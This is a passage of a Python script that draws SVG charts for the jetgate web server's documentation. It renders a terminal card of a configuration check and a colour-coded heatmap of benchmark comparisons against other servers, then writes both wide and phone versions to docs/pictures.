    out += f'<g class="t"><rect x="{left + 2 * char:g}" y="{top - size:g}" width="{w}" height="{size * 1.8:g}" fill="{PAPER}"/><rect x="{left + 2 * char:g}" y="{top + 8 - size * 0.86:g}" width="{char:g}" height="{size * 1.05:g}" fill="{YELLOW}"/></g>'
    for i, (words, colour) in enumerate(screen):
        if words:
            out += f'<text x="{left}" y="{top + 8 + (i + 1.4) * line:g}" font-size="{size}" class="m l" style="fill:{colour};animation-delay:{i * 0.13 - 6.4:.2f}s">{escape(words)}</text>'
    title = "Output of jetgate check /etc/nginx: the configuration is valid, 2 sites in 4 files, followed by two notes with file and line."
    return card(w, round(top + (len(screen) + 1.4) * line + 8), title, out, style)


# ---------------------------------------------------------------------------------------------------------------------------------------
# Every comparison on one map: a row for each load, a column for each number of cores. The colour says how far jetgate leads the best of
# all others, and blue that another server leads.

STEPS = ((20, "#ffc800", "#17191c"), (5, "#d1a200", "#17191c"), (2, "#8d6d00", "#ffffff"), (1.2, "#574407", "#ffffff"), (0, "#352b0c", "#ffffff"))
LEVEL, BEHIND = ("#30353c", "#ffffff"), ("#2c66cf", "#ffffff")
KEY = ((BEHIND[0], "Another server leads"), (LEVEL[0], "Level"), ("#352b0c", "up to 1.2×"), ("#574407", "to 2×"), ("#8d6d00", "to 5×"), ("#d1a200", "to 20×"), (YELLOW, "more"))


def factor(times):
    """39×, 4.1×, 1.02×: enough digits to see the difference, and never one text in two colours."""
    return f"{times:.0f}×" if times >= 9.95 else f"{times:.1f}×" if times >= 1.995 else f"{times:.2f}×"


def core_range(sizes):
    return str(sizes[0]) if len(sizes) == 1 else f"{sizes[0]} to {sizes[-1]}"


def every(w, everything, measure):
    wide, sizes = w == WIDE, everything["sizes"]
    # A load without a comparison in this measure has no row: a steady load, for example, sets the rate itself.
    groups = [group | {"loads": loads} for group in everything["groups"] if (loads := [one for one in group["loads"] if any(verdict(cell, measure) for cell in one["cells"].values())])]
    # On a phone the longer workload titles need the full width above the core counts.
    high, gap, head, counts = (25, 26, 24, 14) if wide else (32, 24, 54, 38)
    names = {"rate": "Requests per second", "p99": "Response time of 99% of the requests", "p999": "Response time of 99.9% of the requests", "cpu": "Processor time per request", "memory": "Memory"}
    tall = [head + high * len(group["loads"]) + gap for group in groups]
    # Two columns that end at about the same height, in the order of the groups.
    half = min(range(1, len(groups)), key=lambda n: max(sum(tall[:n]), sum(tall[n:])), default=len(groups)) if wide else len(groups)
    columns = ((24, groups[:half]), (512, groups[half:])) if wide else ((20, groups),)
    room, cell = (464, 48) if wide else (440, 46)
    out, top, foot, said = "", 158 if wide else 252, 0, []
    for left, part in columns:
        y, first = top, left + room - cell * len(sizes)
        # Once is enough, and a long title in the second column would run into it.
        if left == columns[0][0]:
            out += text(first - 8, y + counts, "Cores", 14 if wide else 16, "q", True)
        for group in part:
            out += text(left, y + 14, group["title"], 16 if wide else 19, "b") + "".join(middle_text(first + cell * (i + 0.5), y + counts, n, 14 if wide else 16, "q") for i, n in enumerate(sizes))
            y += head
            for load in group["loads"]:
                out += text(left, y + high * 0.68, load["title"], 15 if wide else 17, "q")
                for i, cores in enumerate(sizes):
                    x, found = first + cell * i, verdict(load["cells"][cores], measure) if cores in load["cells"] else None
                    if found:
                        times, how = found[1:]
                        fill, ink = LEVEL if how == "level" else BEHIND if how == "behind" else next((a, b) for least, a, b in STEPS if times >= least)
                        out += f'<rect x="{x + 1:g}" y="{y + 1:g}" width="{cell - 2}" height="{high - 2}" rx="3" fill="{fill}"/>' + middle_text(x + cell / 2, y + high * 0.69, factor(times), 14 if wide else 16, "b", f' style="fill:{ink}"')
                        said.append((group["title"], load["title"], cores, *found))
                    else:
                        out += f'<path d="M{x + cell / 2 - 5:g} {y + high / 2:g}h10" stroke="{LINE}" stroke-width="2"/>'
                y += high
            y += gap
        foot = max(foot, y)
    ahead, level, behind = (sum(one[-1] == how for one in said) for how in ("ahead", "level", "behind"))
    left = columns[0][0]
    out += text(left, 44, names[measure], 25 if wide else 24, "b")
    what = f"How many times better jetgate is than the best of the other servers, for every load on {core_range(sizes)} processor cores"
    for i, line in enumerate(wrap(what, 200 if wide else 50)):
        out += text(left, 72 + i * 23, line, 17, "q")
    x, y = left, 98 if wide else 134
    for colour, words in KEY:
        long = 27 + len(words) * (7.8 if wide else 8.4) + 18
        if x + long > w - 10:
            x, y = left, y + 30
        out += f'<rect x="{x}" y="{y}" width="20" height="16" rx="3" fill="{colour}"/>' + text(x + 27, y + 13.5, words, 15 if wide else 17, "q")
        x += long
    if wide:
        out += text(w - 24, 44, f"{ahead} ahead, {level} level, {behind} behind", 17, "b", True)
    else:
        out += text(left, 226, f"{ahead} ahead, {level} level, {behind} behind", 19, "b")
    lost = "; ".join(f"{group}, {load}, {cores} cores: {best}" for group, load, cores, best, _, how in said if how == "behind")
    title = f"{names[measure]}: jetgate against the best of the other servers in {len(said)} comparisons. jetgate leads in {ahead}, {level} are level, another server leads in {behind}{': ' + lost if lost else ''}."
    return card(w, foot - gap + 24, title, out)


def headline_cores(sizes):
    """Use the largest measured size up to 32 cores for the headline and its pictures."""
    return max((n for n in sizes if n <= 32), default=max(sizes, default=2))


def main(cores):
    servers = json.loads((ROOT / "site/src/numbers.json").read_text())
    run = json.loads((ROOT / "bench/results/changes.json").read_text())
    for w, end in ((WIDE, ""), (PHONE, "-phone")):
        pictures = {
            "hero": hero(w, servers, cores, run),
            "tier": tier(w),
            "switching": switching(w),
            "inspection": inspection(w),
            "speed": speed(w, servers, cores),
            "upgrades": upgrades(w, run),
            "check": terminal(w),
        }
        for name, picture in pictures.items():
            (ROOT / "docs/pictures").mkdir(exist_ok=True)
            (ROOT / f"docs/pictures/{name}{end}.svg").write_text(picture)


if __name__ == "__main__":
    samples = (ROOT / "bench/results/field").glob("*/with-*.jsonl")
    main(headline_cores({int(p.parent.name) for p in samples if p.parent.name.isdecimal()}))
